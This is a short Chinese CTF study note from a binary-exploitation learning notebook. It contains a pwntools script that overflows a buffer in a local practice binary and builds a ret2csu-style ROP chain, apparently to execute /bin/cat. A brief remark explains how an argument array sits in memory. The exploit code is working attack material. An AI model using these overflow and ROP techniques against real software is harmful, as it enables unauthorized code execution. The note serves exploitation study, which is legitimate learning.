

![Pasted image 20260826073554.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260826073554.png>)

![Pasted image 20260826073611.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260826073611.png>)

数组是连续的，虽然调试中只显示/bin/cat，但其实是一个数组被传参进去的


```python
from pwn import *
from LibcSearcher import *

# context.arch = 'i386'
context.arch='amd64'
context.os = 'linux'
context.log_level = 'debug'

p=process('./d')
e = ELF('./d')

p.recvuntil(b'I hide some useful text in this elf.Remember to check it!')
payload=cyclic(0x20)+p64(0)+p64(0x40072A)
payload+=p64(0)+p64(1)+p64(0x601068)+p64(0x4007BB)+p64(0x601050)+p64(0)
payload+=p64(0x400710)
p.sendline(payload)

p.interactive()
```